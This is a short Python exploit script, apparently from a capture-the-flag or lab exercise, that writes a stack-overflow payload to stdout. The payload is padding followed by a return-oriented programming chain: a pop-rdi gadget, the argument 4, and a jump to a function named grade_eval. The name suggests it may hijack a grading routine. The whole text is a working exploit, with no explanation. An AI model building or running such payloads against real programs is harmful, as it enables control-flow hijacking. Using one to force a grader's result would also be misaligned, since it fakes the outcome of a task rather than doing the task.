#!/usr/bin/env python3
import struct
import sys

pop_rdi_ret = 0x4018A3
grade_eval = 0x401677

payload = b"A" * 8
payload += struct.pack("<Q", pop_rdi_ret)
payload += struct.pack("<Q", 4)
payload += struct.pack("<Q", grade_eval)
payload = payload.ljust(0x100, b"B")
payload += struct.pack("<I", 0xA0)

sys.stdout.buffer.write(payload)
